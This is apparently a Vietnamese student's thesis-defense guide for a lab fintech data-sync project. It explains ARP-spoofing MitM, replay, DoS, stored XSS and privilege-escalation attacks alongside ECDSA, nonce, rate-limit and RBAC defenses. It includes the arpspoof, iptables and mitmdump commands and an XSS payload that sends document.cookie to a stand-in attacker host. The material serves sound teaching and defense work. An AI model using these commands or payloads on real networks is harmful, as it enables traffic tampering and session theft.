# TÀI LIỆU HƯỚNG DẪN LÝ THUYẾT, CODE & CÔNG CỤ BẢO VỆ ĐỒ ÁN

> **Đề tài:** Nghiên cứu rủi ro an toàn thông tin trong quá trình đồng bộ dữ liệu tự động (Fintech) và đề xuất giải pháp phòng vệ toàn diện.

Tài liệu này tổng hợp toàn bộ **bản chất lý thuyết**, **công cụ thực nghiệm**, **cơ chế code thực tế trong dự án** cho cả 2 phía **Tấn công (Red Team)** và **Phòng thủ (Blue Team)**, kèm bộ **câu hỏi phản biện hay gặp của giảng viên**.

---

## PHẦN 1: KIẾN TRÚC TỔNG THỂ & CÔNG NGHỆ SỬ DỤNG

Hệ thống tách làm **3 nút mạng độc lập** (không gộp chung trên `localhost` khi thực nghiệm) để phản ánh mô hình doanh nghiệp thực tế:

| Thành phần | Công nghệ / Công cụ | File / Thư mục chính | Vai trò |
| :--- | :--- | :--- | :--- |
| **Máy 1 — Core Server & SOC** | NestJS 12, PostgreSQL 16 (Docker), Redis 7 (Docker), Mailpit SMTP (Docker), Next.js 16 + Socket.io | `backend/`, `frontend/`, `docker-compose.yml` | Tiếp nhận API, xác thực đa lớp, lưu lịch sử lãi suất & log cảnh báo, hiển thị SOC Dashboard, bắn mail báo động |
| **Máy 2 — Data Fetcher** | Python 3, `requests`, `cryptography` (ECDSA P-256) | `fetcher/client.py`, `fetcher/crawler.py` | Cào lãi suất thực tế từ Ngân hàng Nhà nước (`sbv.gov.vn`), ký số gói tin và đồng bộ về Server |
| **Máy 3 — Red Team (Hacker)** | Kali Linux, `arpspoof` (`dsniff`), `iptables`, `mitmproxy` (`mitmdump`), Python 3 | `pentest/*.py` | Thực hiện tấn công từ tầng mạng (L2/L3) đến tầng ứng dụng (L7) bám sát OWASP API Security Top 10 |

---

## PHẦN 1A: GIẢI THÍCH CHUYÊN SÂU TÁC DỤNG & CƠ CHẾ TỪNG CÔNG CỤ

### A. Nhóm công cụ Tấn công (Red Team — Kali Linux)

#### 1. `arpspoof` (thuộc bộ công cụ `dsniff`)
- **Tác dụng chính:** Thực hiện tấn công **ARP Spoofing / ARP Cache Poisoning** ở tầng 2 (Data Link Layer) để đứng vào giữa luồng giao tiếp (Man-in-the-Middle) giữa Máy Fetcher và Máy Server.
- **Cơ chế hoạt động:** Giao thức ARP dùng để ánh xạ `Địa chỉ IP -> Địa chỉ MAC` trong mạng LAN và **không có xác thực**. `arpspoof` liên tục phát các gói **ARP Reply giả mạo** vào mạng LAN:
  - Gửi tới Máy Fetcher: *"Tôi là Server (`IP_Server`), địa chỉ MAC của tôi là `MAC_Kali`"* $\rightarrow$ Fetcher gửi mọi gói tin tới MAC của Kali thay vì Server.
  - Gửi tới Máy Server: *"Tôi là Fetcher (`IP_Fetcher`), địa chỉ MAC của tôi là `MAC_Kali`"* $\rightarrow$ Server trả kết quả về MAC của Kali thay vì Fetcher.
- **Ý nghĩa từng tham số trong lệnh `sudo arpspoof -i eth0 -t <IP_Fetcher> -r <IP_Server>`:**
  - `-i eth0`: Chỉ định card mạng trên Kali dùng để phát gói ARP giả.
  - `-t <IP_Fetcher>`: Target (nạn nhân chính muốn đầu độc).
  - `-r <IP_Server>`: Reverse (đầu độc **cả 2 chiều** giữa Fetcher và Server). Nếu thiếu `-r`, gói tin đi qua Kali nhưng gói trả về đi thẳng, làm đứt kết nối TCP.

#### 2. `sysctl` (Cấu hình nhân Linux Kernel)
- **Tác dụng chính:** Điều khiển hành vi định tuyến gói tin của nhân Linux trên máy Kali để Kali hoạt động như một **Router trung gian thầm lặng** thay vì làm nạn nhân mất mạng.
- **Ý nghĩa từng cấu hình:**
  - `net.ipv4.ip_forward=1`: Mặc định Linux **tắt** chuyển tiếp gói tin (vì máy tính thường không phải Router). Nếu để `=0`, khi `arpspoof` kéo gói tin của Fetcher về Kali, Kali thấy IP đích không phải của mình nên **vứt bỏ gói tin luôn** (biến thành tấn công cắt mạng DoS thay vì MitM). Bật `=1` cho phép Kali nhận gói tin và chuyển tiếp đi.
  - `net.ipv4.conf.all.send_redirects=0` & `net.ipv4.conf.eth0.send_redirects=0`: Khi Kali nhận gói tin từ Fetcher và thấy Fetcher với Server ở **cùng một dải mạng**, mặc định nhân Linux sẽ gửi gói **ICMP Redirect** bảo Fetcher *"đừng gửi qua tôi nữa, đi thẳng tới Server đi"* — làm hỏng thế đứng giữa. Tắt cấu hình này để ép gói tin tiếp tục đi qua Kali.

#### 3. `iptables` (Tường lửa & NAT của Linux)
- **Tác dụng chính:** Chặn dòng gói tin HTTP đi ngang qua Kali ở tầng mạng (cổng `3001`) và **ép nó chui vào tiến trình `mitmproxy`** đang nghe ở cổng `8080`.
- **Giải thích từng tham số trong lệnh `sudo iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 3001 -j REDIRECT --to-port 8080`:**
  - `-t nat`: Chọn bảng **NAT (Network Address Translation)**. Bảng mặc định `filter` chỉ cho phép/chặn (`ACCEPT`/`DROP`), còn muốn **đổi cổng đích** của gói tin thì bắt buộc phải dùng bảng `nat`.
  - `-A PREROUTING`: Gắn quy tắc vào chuỗi xử lý **ngay khi gói tin vừa chạm card mạng Kali**, *trước* khi nhân Linux quyết định định tuyến gửi thẳng ra Server.
  - `-i eth0`: Chỉ áp dụng cho gói tin đi vào từ card `eth0`.
  - `-p tcp --dport 3001`: Chỉ bắt gói tin TCP hướng tới cổng `3001` (cổng NestJS Backend), không làm ảnh hưởng các lưu lượng web khác.
  - `-j REDIRECT --to-port 8080`: Đổi đích đến của gói tin sang cổng `8080` trên chính máy Kali (nơi `mitmdump` đang chờ).

#### 4. `mitmproxy` / `mitmdump`
- **Tác dụng chính:** Là bộ **HTTP/HTTPS Intercepting Proxy** có khả năng **lập trình tự động bằng Python**, được chọn thay thế hoàn toàn Burp Suite trong đồ án này.
- **Tại sao dùng `mitmproxy` thay Burp Suite?**
  - Burp Suite mạnh về thao tác **thủ công trên giao diện (GUI)** cho luồng Web người dùng bấm tay. Trong khi đó, luồng đồng bộ Fintech chạy **tự động máy-với-máy (M2M)** mỗi vài giây.
  - `mitmdump` (phiên bản dòng lệnh của `mitmproxy`) cho phép nạp script Python (`-s mitm_tamper.py`) để **tự động hóa 100%** việc bắt gói, phân tích JSON, sửa số liệu `4.85% -> 18.50%` theo thời gian thực mà không cần con người bấm nút "Forward" từng gói.
- **Ý nghĩa các chế độ & tham số:**
  - `--mode transparent`: Chế độ **Proxy trong suốt** — Máy nạn nhân (Fetcher) **không cần cài đặt Proxy** trên máy; nó gửi gói tin bình thường và bị `arpspoof` + `iptables` âm thầm đẩy vào `mitmdump`.
  - `-s mitm_tamper.py`: Nạp Addon Python; hàm `request(self, flow)` tự động chạy mỗi khi có HTTP Request đi qua.
  - `-p 8080`: Cổng lắng nghe khớp với `--to-port 8080` của `iptables`.

#### 5. `arping` & `tcpdump` (Công cụ kiểm tra & bắt gói tầng thấp)
- **`arping -c 3 -I eth0 <IP>`:** Gửi gói ARP Request trực tiếp ở tầng 2 để kiểm tra xem Kali có nhìn thấy địa chỉ MAC thật của nạn nhân trong mạng LAN hay không (và đánh thức ARP cache trước khi chạy `arpspoof`).
- **`tcpdump -i eth0 -n port 3001`:** Công cụ soi gói tin thô (Packet Sniffer) ở tầng mạng, giúp kiểm chứng xem gói tin TCP từ Fetcher đã thực sự đi vào card `eth0` của Kali hay bị thiết bị Wi-Fi/VirtualBox chặn lại.

#### 6. Python `requests` + `concurrent.futures.ThreadPoolExecutor`
- **Tác dụng chính:** Dùng trong các script `replay_attack.py`, `dos_flood.py`, `mitm_xss.py`, `mitm_bola.py` để tự động hóa các đòn tấn công tầng Ứng dụng (L7).
- **`ThreadPoolExecutor(max_workers=10)`:** Tạo 10 luồng song song bắn hàng loạt request đồng thời vào API `/api/rates/sync` nhằm kiểm chứng ngưỡng chịu tải và tốc độ phản ứng của **Redis Rate Limiting**.

---

### B. Nhóm công cụ Hạ tầng & Phòng thủ (Blue Team — Server & Client)

#### 1. Docker & Docker Compose (`docker-compose.yml`)
- **Tác dụng:** Đóng gói cô lập 3 dịch vụ hạ tầng (`attt-postgres`, `attt-redis`, `attt-mailpit`) trong các container riêng biệt, đảm bảo khởi chạy đồng nhất trên mọi máy và tách biệt dữ liệu qua Docker Volumes.

#### 2. Redis 7 (`ioredis` trong NestJS)
- **Tác dụng:** Bộ nhớ đệm lưu trữ hoàn toàn trên **RAM** (tốc độ đọc/ghi dưới 1ms). Được chọn thay cho PostgreSQL ở 2 chức năng nhạy cảm về tốc độ và tính đồng thời:
  - **Rate Limiting:** Đếm số request theo IP (`INCR` + `EXPIRE`) ngay tại cửa ngõ trước khi chạm tới thuật toán giải mã ECDSA tốn CPU.
  - **Chống Replay (Nonce) & Thu hồi phiên (JWT Blacklist):** Dùng lệnh nguyên tử `SET nonce:<uuid> "1" EX 30 NX` để đảm bảo 2 request trùng nhau bắn tới cùng 1 mili-giây vẫn chỉ có 1 request lọt qua, và tự động xóa sau 30 giây (`TTL`) để không tràn RAM.

#### 3. Mailpit (`axllent/mailpit`) + Nodemailer
- **Tác dụng:** Mailpit là một **SMTP Mail Server cục bộ (Port `1025`) kèm giao diện Webmail (`Port 8025`)** chạy trong Docker.
- **Lý do sử dụng:** Backend dùng thư viện **Nodemailer** gửi email HTML thật qua giao thức SMTP khi phát hiện tấn công. Dùng Mailpit giúp xem ngay email báo động trực quan mà không bị Gmail khóa tài khoản vì gửi hàng loạt email cảnh báo khi demo L7 DoS.

#### 4. Thư viện Mật mã `cryptography` (Python) & `node:crypto` (NestJS)
- **Tác dụng:** Thực hiện ký số và xác minh chữ ký **bất đối xứng ECDSA trên đường cong Elliptic `SECP256R1` (NIST P-256) kết hợp hàm băm `SHA-256`**. Python giữ khóa bí mật (Private Key) để ký, NestJS chỉ giữ khóa công khai (Public Key) để xác minh.

#### 5. Socket.io & Next.js Security Headers
- **Socket.io (`AlertGateway`):** Giữ kết nối WebSocket hai chiều đẩy dữ liệu lãi suất mới và cảnh báo tấn công đỏ lên Dashboard theo thời gian thực (**Real-time SOC**) không cần tải lại trang.
- **Next.js Headers (`next.config.ts`):** Thiết lập `Content-Security-Policy (CSP)`, `X-XSS-Protection`, `X-Frame-Options: DENY` để khóa chặt khả năng thực thi mã độc trên trình duyệt quản trị.

---

## PHẦN 2: CHI TIẾT 5 KỊCH BẢN TẤN CÔNG (RED TEAM)

### Kịch bản 1: Data Tampering (Thao túng dữ liệu trên đường truyền — MitM)

1. **Lý thuyết & Rủi ro:**
   - Giao thức **ARP (Address Resolution Protocol)** không có cơ chế xác thực nguồn gốc. Hacker ngồi cùng mạng LAN/Wi-Fi có thể gửi gói **ARP Reply giả mạo** để đầu độc bảng ARP cache của nạn nhân (`arpspoof`), khiến Máy 2 (Fetcher) tưởng Máy 3 (Kali) là Máy 1 (Server) và ngược lại.
   - Khi luồng đồng bộ chạy trên **HTTP trần** (hoặc HTTPS bị giải mã tại Proxy trung gian), Hacker đọc được toàn bộ JSON payload và sửa đổi số liệu tài chính trước khi chuyển tiếp tới Server.
2. **Công cụ sử dụng:**
   - `sysctl` (bật `ip_forward=1`, tắt `send_redirects=0`).
   - `arpspoof` (thuộc gói `dsniff`) — đầu độc bảng ARP 2 chiều.
   - `iptables` (bảng `nat`, chain `PREROUTING`, target `REDIRECT --to-port 8080`) — bẻ lưu lượng cổng `3001` vào `mitmproxy`.
   - `mitmdump --mode transparent -s mitm_tamper.py -p 8080` — proxy chặn bắt và tự động sửa payload.
3. **Code thực thi (`pentest/mitm_tamper.py`):**
   - Class `DataTamperer`, hàm `request(self, flow)` lọc các request `POST` tới `/api/rates/sync`.
   - Phân tích JSON body, tìm kỳ hạn `ON` sửa thành **`18.50%`**, tìm `1W` sửa thành **`25.00%`**, rồi ghi đè `flow.request.text` và thả gói tin đi tiếp.
4. **Kết quả:**
   - **Phase 1 (Tắt bảo mật):** Server trả `HTTP 200 OK`, ghi đè lãi suất giả `18.50%` vào PostgreSQL và hiển thị vọt đỉnh đỏ trên Dashboard.
   - **Phase 3 (Bật bảo mật):** Bị chặn ngay bởi chữ ký ECDSA (`HTTP 401 ECDSA_SIGNATURE_MISMATCH`).

---

### Kịch bản 2: Replay Attack (Tấn công phát lại gói tin)

1. **Lý thuyết & Rủi ro (OWASP API2 / Business Logic):**
   - Hacker bắt giữ một gói tin đồng bộ **hợp lệ** trong quá khứ (kể cả khi gói tin đó có chữ ký số hợp lệ).
   - Sau đó Hacker bắn lại chính nguyên bản gói tin đó nhiều lần để: (a) ghi đè dữ liệu cũ lên dữ liệu thị trường mới nhất làm sai lệch giá, hoặc (b) kích hoạt lặp lại các tác vụ tính toán nặng phía Server, phá vỡ tính lũy đẳng (**Idempotency**).
2. **Công cụ sử dụng:** Python + thư viện `requests` (thay thế hoàn toàn Burp Suite Repeater).
3. **Code thực thi (`pentest/replay_attack.py`):**
   - Hàm `run_replay()` sử dụng `STALE_PAYLOAD` (lãi suất cũ `1.20%`) và gửi lặp lại `--count` lần tới `POST /api/rates/sync`.
   - Khi chạy với `--with-headers`, script đính kèm `x-timestamp` cũ trễ **900 giây** (15 phút trước) và `x-nonce` cố định (`11111111-2222-3333-4444-555555555555`).
4. **Kết quả:**
   - **Phase 1 (không `--with-headers`):** Server chấp nhận `HTTP 200`, ghi đè dữ liệu cũ `1.20%`.
   - **Phase 3:** Server chặn ngay với `HTTP 403` (`TIMESTAMP_EXPIRED_OR_STALE` nếu quá 30s, hoặc `REPLAY_ATTACK_DETECTED` nếu phát lại cùng Nonce trong 30s).

---

### Kịch bản 3: L7 DoS Attack (Tấn công từ chối dịch vụ tầng Ứng dụng)

1. **Lý thuyết & Rủi ro (OWASP API4 — Unrestricted Resource Consumption):**
   - Xác minh chữ ký bất đối xứng (ECDSA) là phép toán mật mã tiêu tốn nhiều chu kỳ CPU.
   - Nếu không có lớp chặn lưu lượng ở cửa ngõ, Hacker chỉ cần gửi hàng loạt request chứa chữ ký rác để ép Backend liên tục tính toán giải mã $\rightarrow$ cạn kiệt CPU, sập dịch vụ (Asymmetric Crypto Exhaustion).
2. **Công cụ sử dụng:** Python `concurrent.futures.ThreadPoolExecutor` + `requests`.
3. **Code thực thi (`pentest/dos_flood.py`):**
   - Hàm `run_flood()` tạo nhiều luồng (`--threads 10`) bắn đồng thời hàng loạt request rác (`--count 30`) vào `/api/rates/sync` với header `x-signature` giả và `x-enforce-security: true`.
4. **Kết quả:**
   - **Phase 1:** Toàn bộ request đi xuyên thẳng vào xử lý bên trong.
   - **Phase 3:** 15 request đầu chạm tới tầng kiểm tra chữ ký (`HTTP 401/403`); từ request thứ 16 trở đi trong cửa sổ 10 giây bị **Redis Rate Limiter** chặn đứng ngay tại RAM với mã **`HTTP 429 TOO MANY REQUESTS`** trong vài mili-giây, không tốn 1 chu kỳ CPU nào cho ECDSA.

---

### Kịch bản 4: Stored XSS Injection (Mã độc chéo trang lưu trữ)

1. **Lý thuyết & Rủi ro (OWASP API8 / Web XSS):**
   - Lợi dụng việc Server lưu các trường chuỗi từ request vào Database (`sync_records.source` hoặc `security_alerts`) rồi hiển thị lên SOC Dashboard cho Admin xem.
   - Nếu không lọc đầu vào và không cấu hình bảo vệ cookie, mã JavaScript độc hại sẽ tự chạy trên trình duyệt Admin khi mở Dashboard, đọc `document.cookie` để đánh cắp phiên đăng nhập.
2. **Công cụ sử dụng:** `mitmproxy` (`mitmdump -s mitm_xss.py`) hoặc chạy trực tiếp `python3 mitm_xss.py`.
3. **Code thực thi (`pentest/mitm_xss.py`):**
   - Chèn payload `<script>alert(...)</script>` hoặc `<img src=x onerror="fetch('http://kali-hacker:9999/steal?c='+document.cookie)">` vào trường `source` của JSON gửi tới `/api/rates/sync`.
4. **Kết quả:**
   - **Phase 1:** Backend trả `HTTP 200`, lưu nguyên trạng chuỗi mã độc vào PostgreSQL.
   - **Phase 3:** `SecurityGuard` phát hiện mẫu script độc hại $\rightarrow$ bắn cảnh báo **`STORED_XSS_ATTEMPT`**, chạy `sanitizePayload()` làm sạch chuỗi, đồng thời JWT nằm trong `HttpOnly` Cookie và Frontend có `Content-Security-Policy` nên Hacker không thể đọc cookie hay chạy script.

---

### Kịch bản 5: BOLA / BFLA (Leo thang đặc quyền API)

1. **Lý thuyết & Rủi ro (OWASP API1 — Broken Object Level Authorization & API5 — Broken Function Level Authorization):**
   - **BFLA:** Người dùng thường (`USER`) gửi tham số nhạy cảm (`"role": "ADMIN"`) trong payload để tự nâng cấp quyền hạn chức năng khi Server tin tưởng mù quáng dữ liệu từ Client (Mass Assignment / thiếu kiểm tra vai trò).
   - **BOLA:** Người dùng gửi `user_id` của tài khoản khác (`"user_id": "usr_admin_01"`) để sửa đổi dữ liệu không thuộc quyền sở hữu của mình.
2. **Công cụ sử dụng:** `mitmproxy` (`mitmdump -s mitm_bola.py`) hoặc chạy trực tiếp `python3 mitm_bola.py`.
3. **Code thực thi (`pentest/mitm_bola.py`):**
   - Bước 1: Đăng nhập hợp lệ bằng tài khoản thường `user / user@fintech2026` (`POST /api/auth/login`) để lấy JWT hợp lệ có `role: USER`.
   - Bước 2: Gửi `PATCH /api/auth/profile` kèm payload giả mạo `{"role": "ADMIN", "user_id": "usr_admin_01"}`.
4. **Kết quả:**
   - **Phase 1:** Server trả `HTTP 200`, chấp nhận tự cấp quyền `ADMIN`.
   - **Phase 3:** Bị chặn đứng với **`HTTP 403 Forbidden`** (`BOLA_CROSS_TENANT_VIOLATION` / `BOLA_BFLA_UNAUTHORIZED_ACCESS`), đồng thời ghi nhận sự cố `BOLA_BFLA_ESCALATION` lên Dashboard và gửi email cảnh báo.

---

## PHẦN 3: KIẾN TRÚC PHÒNG THỦ ĐA LỚP CHỦ ĐỘNG (BLUE TEAM)

Hệ thống áp dụng nguyên tắc **Active Defense in Depth** (Phòng thủ chiều sâu) với thứ tự các lớp kiểm soát từ ngoài vào trong:

```text
Request -> [1. RateLimitGuard (Redis RAM)]
        -> [2. SecurityGuard: XSS Detect & Sanitize]
        -> [3. SecurityGuard: Unix Timestamp (30s)]
        -> [4. SecurityGuard: Redis Nonce (SET NX EX 30)]
        -> [5. SecurityGuard: ECDSA P-256 Signature Verify]
        -> [6. AuthGuard + RolesGuard (RBAC & BOLA Check)]
        -> Controller / PostgreSQL
```

### Lớp 1: Chống L7 DoS bằng Redis Rate Limiting (`backend/src/security/rate-limit.guard.ts`)
- **Cơ chế:** Chạy **trước** `SecurityGuard` (để chặn ngay tại cửa ngõ trên RAM trước khi tốn CPU giải mã ECDSA).
- **Code chính:**
  - `RateLimitGuard` gọi `redisService.incrementRateLimit(key, windowSeconds)` với `key = ratelimit:<IP>:rates_sync`.
  - Ngưỡng cấu hình: **`maxRequests = 15`**, **`windowSeconds = 10`**.
  - Nếu `currentCount > 15`: quăng `HttpException` **`429 TOO MANY REQUESTS`** (`RATE_LIMIT_EXCEEDED`), lưu cảnh báo `L7_DOS_ATTACK`, bắn Socket.io và gửi email cảnh báo.

### Lớp 2: Chống Replay Attack bằng Timestamp + Redis Nonce (`backend/src/security/security.service.ts` & `redis.service.ts`)
- **Cơ chế 2 lớp (kết hợp thời gian + tính duy nhất):**
  1. **Unix Timestamp (`verifyTimestamp`):** Kiểm tra header `x-timestamp`. Nếu độ lệch `|serverTime - clientTime| > 30 giây`, từ chối ngay với `HTTP 403` (`TIMESTAMP_EXPIRED_OR_STALE`). Ngăn Hacker dùng lại gói tin cũ từ quá khứ.
  2. **Redis Nonce (`checkAndSetNonce`):** Mỗi gói tin từ Python mang một `UUID v4` duy nhất ở header `x-nonce`. Backend thực thi lệnh nguyên tử trên Redis:
     ```text
     SET nonce:<uuid> "1" EX 30 NX
     ```
     - `NX` (Only set if Not eXists): chỉ thành công nếu key chưa tồn tại.
     - `EX 30`: tự động xóa sau 30 giây (khớp với cửa sổ Timestamp để RAM Redis không bị phình to vô hạn).
     - Nếu Hacker phát lại gói tin **ngay ở giây thứ 2** (khi Timestamp vẫn còn hạn 30s), lệnh `SET ... NX` trả về `null` $\rightarrow$ chặn ngay với `HTTP 403` (`REPLAY_ATTACK_DETECTED`).

### Lớp 3: Chữ ký số bất đối xứng ECDSA P-256 (`fetcher/client.py` & `backend/src/security/security.service.ts`)
- **Tại sao chọn ECDSA thay vì HMAC:**
  - HMAC dùng chung 1 khóa bí mật (`SECRET_KEY`) ở cả Client và Server $\rightarrow$ nếu Server (hoặc 1 node xác minh) bị lộ khóa, Hacker có thể tự giả mạo chữ ký; không có tính **chống chối bỏ (Non-repudiation)**.
  - **ECDSA (`SECP256R1` / `prime256v1` + `SHA-256`):** Chỉ **Python Fetcher** giữ **Private Key** (`ecdsa_private_key.pem`) để ký; **NestJS Backend** chỉ giữ **Public Key** (`ecdsa_public_key.pem`) để xác minh. Kể cả khi Hacker chiếm được Public Key trên Server cũng **không thể tạo chữ ký giả**.
- **Chuẩn hóa Canonical JSON:**
  - Trước khi ký và xác minh, cả Python (`json.dumps(..., sort_keys=True, separators=(",", ":"))`) và NestJS (`SecurityService.canonicalize()`) đều sắp xếp key theo alphabet và xóa mọi khoảng trắng để chuỗi byte băm khớp nhau 100%.
  - Chuỗi đem ký: `"{timestamp}:{nonce}:{canonicalBody}"`.
  - Sai lệch dù chỉ **1 bit** $\rightarrow$ `crypto.createVerify('SHA256')` trả `false` $\rightarrow$ từ chối `HTTP 401` (`ECDSA_SIGNATURE_MISMATCH`).

### Lớp 4: Phòng thủ Stored XSS đa tầng (`sanitize.util.ts`, `auth.controller.ts`, `next.config.ts`)
1. **Input Sanitization (`backend/src/security/sanitize.util.ts`):** Hàm `sanitizeString()` và `sanitizePayload()` dùng regex loại bỏ `<script>`, `<iframe>`, `<object>`, `<svg>`, event handler (`onerror=`, `onload=`...), giao thức `javascript:`, và chuyển `< > " ' &` sang HTML Entities.
2. **HttpOnly Cookie (`backend/src/auth/auth.controller.ts`):** `res.cookie('admin_jwt', token, { httpOnly: true, sameSite: 'lax' })` — JavaScript trên trình duyệt (`document.cookie`) không thể đọc được JWT.
3. **CSP & Security Headers (`frontend/next.config.ts`):** Cài đặt `Content-Security-Policy`, `X-XSS-Protection: 1; mode=block`, `X-Frame-Options: DENY`, `X-Content-Type-Options: nosniff`.

### Lớp 5: Phòng thủ BOLA / BFLA & Quản lý phiên (`roles.guard.ts`, `auth.service.ts`)
- **RBAC (`RolesGuard` + `@Roles(...)`):** Kiểm tra `user.role` trích xuất từ JWT đã xác minh chữ ký phía Server, tuyệt đối không tin `role` do Client gửi lên trong body.
- **Chống BOLA (`AuthService.updateProfile`):** Kiểm tra nếu `body.user_id && body.user_id !== currentUser.sub` khi không phải `ADMIN` $\rightarrow$ chặn `403 BOLA_CROSS_TENANT_VIOLATION` và bắn cảnh báo `BOLA_BFLA_ESCALATION`.
- **Giao diện Frontend (`frontend/src/app/page.tsx`):** Khóa nút chuyển Phase, ẩn `Hòm Thư SOC` và khóa `Attack Radar` đối với tài khoản `USER` hoặc chưa đăng nhập (`Guest`).
- **Token Blacklist (`AuthService.logout`):** Khi đăng xuất, `jti` của JWT được đưa vào Redis Blacklist với TTL đúng bằng thời gian sống còn lại của token.

### Lớp 6: Đa đường truyền dự phòng & Phản ứng chủ động
- **Multi-Channel Redundancy (`fetcher/client.py --redundant`):** Gửi song song qua kênh chính (`PRIMARY_WIFI`) và kênh phụ (`BACKUP_4G`) khi bị nhiễu/chặn mạng; phía Backend dùng Redis Nonce để đảm bảo tính duy nhất.
- **Active Response (`AlertGateway` + `MailService`):** Khi bất kỳ chốt chặn nào kích hoạt lỗi bảo mật, hệ thống đồng thời: (1) lưu vào PostgreSQL (`security_alerts`), (2) bắn cảnh báo đỏ real-time qua Socket.io lên Dashboard, và (3) gửi email HTML khẩn cấp qua Nodemailer tới Mailpit SMTP (`:1025` $\rightarrow$ xem tại `:8025`).

---

## PHẦN 4: BỘ CÂU HỎI LÝ THUYẾT & PHẢN BIỆN CỦA GIẢNG VIÊN

### Câu 1: Tại sao phải tách code cào dữ liệu (Fetcher) ra máy riêng mà không chạy chung trên Server để khỏi bị MitM?
- **Trả lời:** Để chung trên Core Server **không làm hết MitM** (vì Server vẫn phải kết nối ra Internet để kéo số liệu từ `sbv.gov.vn`), mà còn vi phạm nguyên tắc **phân vùng mạng (Network Segmentation)**: buộc Core Database phải tiếp xúc gián tiếp với rủi ro từ bên ngoài (lỗi parser HTML, SSRF, RCE). Ngoài ra, tách riêng giúp cô lập tài nguyên (tránh scraper treo hoặc tràn RAM làm sập API khách hàng) và triển khai đa đường truyền dự phòng (Wi-Fi + 4G).

### Câu 2: Tại sao không dùng luôn HTTPS từ đầu mà phải dùng HTTP, ngoài thực tế có ai dùng HTTP không?
- **Trả lời:** Ở lớp biên (Internet), hệ thống thực tế dùng HTTPS. Nhưng bên trong mạng nội bộ doanh nghiệp, rất nhiều hệ thống dùng **SSL Termination** (Load Balancer giải mã HTTPS ở ngoài rồi chuyển tiếp bằng HTTP trần vào các microservice bên trong cho nhẹ CPU và dễ quản lý chứng chỉ IP nội bộ). Phase 1 chạy HTTP để chứng minh rủi ro khi tin cậy mù quáng vào mạng nội bộ.
- **Quan trọng hơn:** Kể cả khi bật HTTPS, **một mình HTTPS vẫn KHÔNG ĐỦ** vì: (1) nếu máy trạm bị cài CA giả qua Proxy, `mitmproxy` vẫn giải mã được HTTPS; (2) HTTPS không chặn được L7 DoS, BOLA/BFLA, hay Stored XSS vì đó đều là request hợp lệ ở tầng TLS. Do đó phải dùng **Defense in Depth** (HTTPS + ECDSA + Nonce + Redis Rate Limit + RBAC).

### Câu 3: Tại sao phải kết hợp cả Timestamp (30s) VÀ Redis Nonce? Chỉ dùng 1 cái có được không?
- **Trả lời:** Không đủ nếu đứng một mình:
  - **Nếu chỉ dùng Timestamp (30s):** Hacker vẫn có thể phát lại gói tin liên tục **trong vòng 29 giây đầu tiên** trước khi hết hạn.
  - **Nếu chỉ dùng Redis Nonce (không có Timestamp):** Nếu muốn chặn gói tin cũ từ tháng trước, Server buộc phải lưu vĩnh viễn hàng tỷ Nonce trong RAM Redis gây tràn bộ nhớ.
  - **Kết hợp cả hai:** Timestamp giới hạn tuổi thọ tối đa 30s, nhờ đó Redis chỉ cần giữ Nonce đúng **30 giây (`EX 30`)** rồi tự giải phóng RAM, đồng thời chặn phát lại ngay từ giây thứ 1 (`NX`).

### Câu 4: Tại sao `RateLimitGuard` phải đặt chạy TRƯỚC `SecurityGuard`?
- **Trả lời:** Vì xác minh chữ ký số **ECDSA** tốn nhiều tài nguyên CPU, còn kiểm tra **Redis Rate Limit** thực hiện trên RAM chỉ tốn dưới 1 mili-giây (`INCR`). Đặt `RateLimitGuard` đứng trước ở cửa ngõ giúp loại bỏ 100% traffic L7 DoS (`HTTP 429`) trước khi nó kịp chạm tới hàm xác minh mật mã, bảo vệ CPU cho Core Server.

### Câu 5: Sự khác biệt giữa `ECDSA` (bất đối xứng) và `HMAC` (đối xứng) trong bài toán này?
- **Trả lời:** HMAC dùng chung 1 `SECRET_KEY` ở cả bên gửi và bên nhận, nên nếu bên xác minh (Backend) bị lộ key thì kẻ tấn công giả mạo được gói tin. Với **ECDSA (P-256)**, chỉ Data Fetcher giữ Private Key để ký; Backend chỉ giữ Public Key để kiểm tra $\rightarrow$ giảm thiểu bề mặt tấn công và đảm bảo tính chống chối bỏ.

### Câu 6: Nếu `mitmproxy` sửa payload JSON nhưng vẫn giữ nguyên chữ ký ECDSA cũ thì chuyện gì xảy ra?
- **Trả lời:** Khi Backend nhận gói tin, `SecurityService` chuẩn hóa lại body đã bị sửa (`canonicalize`) và ghép với `timestamp:nonce` để đối chiếu với chữ ký cũ bằng Public Key. Vì hàm băm **SHA-256** có tính chất hiệu ứng tuyết lở (Avalanche Effect — đổi 1 bit làm thay đổi hoàn toàn mã băm), chữ ký sẽ không khớp $\rightarrow$ Backend từ chối ngay (`401 ECDSA_SIGNATURE_MISMATCH`) và kích hoạt báo động đỏ + gửi mail.

### Câu 7: Nếu Hacker có được JWT của Admin qua lỗ hổng XSS hoặc cách nào khác, nhưng Admin đã bấm Đăng xuất thì sao?
- **Trả lời:** Theo chuẩn mặc định, JWT là **Stateless** nên dù người dùng bấm Đăng xuất ở Frontend, token đó vẫn còn hiệu lực cho tới khi hết hạn (`2h`). Hệ thống đã khắc phục bằng cách kết hợp **`HttpOnly` Cookie** (chống JS đọc token) và **Redis Token Blacklist** (`jti` của token bị đưa vào Redis với TTL bằng thời gian sống còn lại khi gọi `/api/auth/logout`), khiến token bị thu hồi ngay lập tức.
